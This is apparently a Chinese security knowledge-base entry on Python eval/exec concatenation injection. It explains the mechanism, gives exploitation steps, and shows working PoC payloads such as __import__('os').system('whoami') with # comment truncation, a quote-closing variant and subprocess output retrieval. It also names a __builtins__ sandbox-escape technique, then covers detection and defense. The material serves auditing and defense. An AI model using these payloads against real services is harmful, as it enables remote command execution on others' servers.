---
id: web-python-eval-exec-concat-expression-injection
title: Python eval/exec 拼接表达式注入：可控参数拼入待求值字符串，注释截断后缀执行任意表达式
type: scenario
domain: web
path: web/python
technique: python-eval-exec-concat-expression-injection
tags:
- python
- eval
- exec
- code-injection
- rce
- comment
- web
- audit
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: verifier-V1241
  verified_at: '2026-12-14T10:14:27+08:00'
  notes: 已对照原文全文与26张图核对：eval/exec 差异（赋值/import/返回值）、addition eval("%s + %s") 拼接注入、# 注释截断返回0与0+2返回2、globals 命名空间示例、__builtins__ 白名单下 __import__ 报错、().__class__.__bases__[0].__subclasses__() 子类遍历与 subprocess.Popen 下标实例化、ast.literal_eval 报 malformed string 均一致。原文为语言级通用讲解，未标注受影响版本，未设置 versions。PoC 未本机复跑；frontmatter 无 sources/source_url。
url: /docs/web/python/web-python-eval-exec-concat-expression-injection/
draft: false
kb_aliases:
- eval 注入
- exec 注入
- Python 代码注入
- 表达式拼接注入
- eval 注释截断
- __import__ os.system
---

## 一句话结论

当应用把用户可控片段拼接/格式化进 `eval()` 或 `exec()` 的待求值字符串（如 `eval("%s + %s" % (a, b))`）时，攻击者提交 `__import__('os').system('cmd')` 并在末尾用 `#` 注释掉拼接后缀，即可在服务端进程内执行任意 Python 表达式或系统命令。

## 原理

- `eval` 把字符串当作**表达式**求值并返回结果；`exec` 把字符串当作**语句块**执行（可赋值、可 `import`），返回值恒为 `None`。两者的第一个参数都被 Python 解析器当作代码，而不是数据。
- 语句与表达式的能力差异：`eval("import os")` 是语法错误（`import` 是语句），但 `eval("__import__('os')")` 合法（函数调用是表达式）；`exec("import os")`、`exec("a=2")` 都合法，且 `exec` 能修改变量、`eval` 不能。
- 拼接求值模型：`eval("%s + %s" % (a, b))` 实际求值的是「a 的字符串内容 + b 的字符串内容」。传入 `a = "__import__('os').system('whoami')#"` 后，表达式变为 `__import__('os').system('whoami')# + 2`，`#` 把后续 `+2` 注释掉；`os.system` 返回退出码 0，因此整个 `eval` 返回 0。未加 `#` 时求值为 `0 + 2`，返回 2——返回值差异只是表面现象，命令副作用在求值过程中已经发生。
- 为什么成立：`eval`/`exec` 的语义就是「字符串即代码」，字符串拼接不会改变语法解析边界；任何按字面量做的关键字黑名单，都可以用引号闭合、`#` 截断、编码/拼接、对象图遍历等等价写法绕过。
- 注入位置不止表达式中间：参数被单/双引号包裹在字符串字面量里时，先闭合引号再 `#` 注释剩余代码（如 `11')+__import__('os').system('id')#`）；被拼进属性名/函数名位置时，可直接注入任意属性表达式。

## 触发条件

- 服务端代码把不可信数据（请求参数、请求头、文件名、数据库/配置值、反序列化出的字段）拼接、`%` 格式化或 f-string 插值进 `eval`/`exec` 的字符串参数；
- 拼接后的整串作为 Python 代码解析，而不是走 `ast.literal_eval`、`json.loads` 等数据解析；
- 目标进程具备执行命令所需权限（默认具备；即使无命令权限，也可读文件、发起网络请求、篡改进程内状态）。
- 常见审计点：`eval(`、`exec(`、`compile(`；`eval(f"...{user_input}...")`、`eval("%s" % x)`、`eval(request.args[...])`、客户端数据 base64 解码后 `eval`。

## 利用步骤

1. 定位 sink 与拼接方式：确认参数是作为整个表达式、字符串字面量内部，还是属性/函数名位置；提交 `1+1`、`print(1)` 等观察错误回显与响应差异，判断代码是否真的被求值。
2. 试探边界：若参数被引号包裹，用对应的 `'`/`"` 闭合，再用 `#` 注释掉剩余后缀；若被括号包裹，先补 `)`。
3. 导入并执行：表达式场景用 `__import__('os').system('id')`（`import` 语句在 eval 中不合法）；语句场景（exec）直接写 `import os;os.system('id')`。
4. 取回显：`eval` 有返回值，可把命令输出带回（如 `__import__('subprocess').check_output('id', shell=True).decode()`）；无回显时改用写文件、HTTP/DNS 外带或反弹 shell。
5. 注意传输层编码：URL 中 `#` 要编码为 `%23`、`+` 为 `%2b`、空格为 `%20`；若服务端做了 base64 解码等预处理，按实际层数编码。

## PoC

```python
def addition(a, b):
    return eval("%s + %s" % (a, b))

addition(1, 2)  # 正常：3

# 注入：a 传入任意表达式，末尾 # 注释掉 "+ 2"
addition("__import__('os').system('whoami')#", 2)  # 执行 whoami，返回 0
addition("__import__('os').system('whoami')", 2)   # 未注释：0 + 2，返回 2
```

```python
# exec 语句场景：可赋值、可直接 import
exec("import os;os.system('id')")
```

## 变体与关联

- **引号闭合型**：`eval(f"Engine.{engine}.search('{query}', ...)")` 这类把参数拼进字符串字面量的写法，用 `11')+__import__('os').system('id') #` 闭合单引号、`+` 串联表达式、`#` 注释后缀（见 [[web-python-searchor-eval-engine-query-import-os-system-rce]]）。
- **数据解析误用代码求值**：客户端数据 base64 解码后直接 `eval` 当字典用（见 [[web-python-django-login-eval-base64-user-input-rce]]）；正确做法是 `json.loads`/`ast.literal_eval`。
- **限制 `__builtins__` 不是沙箱**：`{'__builtins__': None}` 或白名单内建函数都能被 `().__class__.__bases__[0].__subclasses__()` 子类遍历绕过，重新拿到 `os`/`subprocess`（见 [[binary-pwn-sandbox-escape-python-jail-subclass-traversal]]、[[binary-pwn-sandbox-escape-python-builtins-none-list-dict-alias]]）。
- **隐式求值入口**：Python 2 的 `input()` 等价于 `eval(raw_input())`（见 [[binary-pwn-sandbox-escape-python2-input-auto-eval-rce]]）；其他语言同类问题如 Node.js SSJI（见 [[web-nodejs-ssji-eval-function-command-execution]]）。
- **绕过深化**：字符黑名单可用 `%c`/`chr`/拼接构造字符串（见 [[web-python-eval-percent-c-char-blacklist-file-read]]），Unicode/NFKC 与 `exec`/`compile` 突破单表达式限制（见 [[binary-pwn-sandbox-escape-python-eval-filter-bypass]]）。

## 检测与防御

- **根治**：不要把不可信输入交给 `eval`/`exec`。数据解析用 `ast.literal_eval`（仅接受 strings/bytes/numbers/tuples/lists/dicts/sets/bool/None，非法输入直接抛 `ValueError`）或 `json.loads`；必须动态调用时用「名字 → 函数/方法」的字典白名单，而不是拼字符串。
- **审计**：全局搜索 `eval(`、`exec(`、`compile(`，重点看登录、设备上报、报表/查询、模板辅助函数等接受外部输入的路径；确认传给它们的是否为格式化/拼接后的用户数据。
- **检测**：请求参数中出现 `__import__`、`os.system`、`subprocess`、`check_output`、闭合引号 + `#`、`base64 -d` 等组合；响应或日志出现 `SyntaxError`/`NameError` 且调用栈含 `eval`；Web 进程派生 `id`/`sh`/`curl` 等异常子进程。
- **防御边界**：`{'__builtins__': None}`/`{}`/白名单只是提高门槛，对象图遍历可绕过，不能当安全边界；真正的隔离需要独立进程 + 低权限用户 + seccomp/容器/WASM。WAF 关键字黑名单可被编码与拼接绕过，只能作为补充检测。
